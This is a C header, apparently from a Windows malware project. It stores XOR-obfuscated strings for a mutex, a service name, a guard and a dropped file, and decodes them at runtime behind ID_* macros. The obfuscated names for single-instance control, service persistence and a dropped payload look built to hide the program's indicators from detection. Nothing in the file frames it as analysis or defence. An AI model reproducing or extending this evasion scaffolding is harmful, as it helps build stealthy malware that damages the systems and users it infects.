#pragma once
enum { KB_MUTEX=0, KB_SVC, KB_GUARD, KB_DROP };
#define KB_N 4
static const unsigned char KB_SEED = 13;
static const unsigned char KB_B[KB_N][96] = {
    { 16,67,78,113,76,66,65,87,38,41,12,108,84,94,87,71,25,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0 },
    { 19,38,25,30,213,192,241,255,203,202,227,193,221,154,250,230,236,217,217,139,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0 },
    { 20,153,180,189,176,167,148,156,150,101,94,98,120,125,31,5,1,6,116,40,20,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0 },
    { 23,124,83,88,19,10,43,49,53,0,57,7,27,32,176,184,162,163,147,205,158,210,198,160,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0 },
};
static char KB_A[KB_N][96];
static WCHAR KB_W[KB_N][96];
static int kb_done;
static void KB_init(void) { int i, j, n; unsigned char k;
  for (i = 0; i < KB_N; i++) { n = KB_B[i][0]; k = (unsigned char)(KB_SEED + i * 0x5D);
    for (j = 1; j <= n; j++) KB_A[i][j-1] = (char)(KB_B[i][j] ^ (unsigned char)(k + j * 7));
    KB_A[i][n] = 0; MultiByteToWideChar(CP_UTF8, 0, KB_A[i], -1, KB_W[i], 96); } }
static const char* KB_pa(int i) { if (!kb_done) { kb_done = 1; KB_init(); } return KB_A[i]; }
static const WCHAR* KB_pw(int i) { if (!kb_done) { kb_done = 1; KB_init(); } return KB_W[i]; }
#define ID_MUTEX KB_pa(KB_MUTEX)
#define ID_SVC   KB_pw(KB_SVC)
#define ID_GUARD KB_pw(KB_GUARD)
#define ID_DROP  KB_pw(KB_DROP)
static void _join(WCHAR* d, const WCHAR* a) { lstrcatW(d, L"\\"); lstrcatW(d, a); }
